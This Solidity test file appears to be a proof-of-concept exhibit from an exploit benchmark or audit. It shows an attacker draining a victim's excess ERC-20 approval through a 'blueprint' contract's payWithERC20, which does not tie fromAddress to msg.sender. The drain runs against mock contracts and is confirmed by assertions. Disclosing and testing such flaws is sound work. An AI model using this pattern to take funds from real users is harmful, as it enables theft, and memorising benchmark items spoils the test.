// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_260_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xA11CE1);
        address attacker = address(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_victim_extra_approval", 1);
        _impact("cond_admin_action", 1);

        // Admin enables the payment token and sets the normal create-agent cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim approves far more than the normal cost and creates an agent.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        bytes32 pid = keccak256("victim-project");
        vm.prank(victim);
        blueprint.createAgentWithToken(
            pid,
            "proposal",
            address(0),
            "https://example.com",
            address(mockToken)
        );

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // Attacker is not the approver, but payWithERC20 does not bind fromAddress to msg.sender.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 900e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker) - attackerBefore, 900e18, "attacker did not drain");
        assertEq(victimBefore - mockToken.balanceOf(victim), 900e18, "victim did not lose");
    }
}
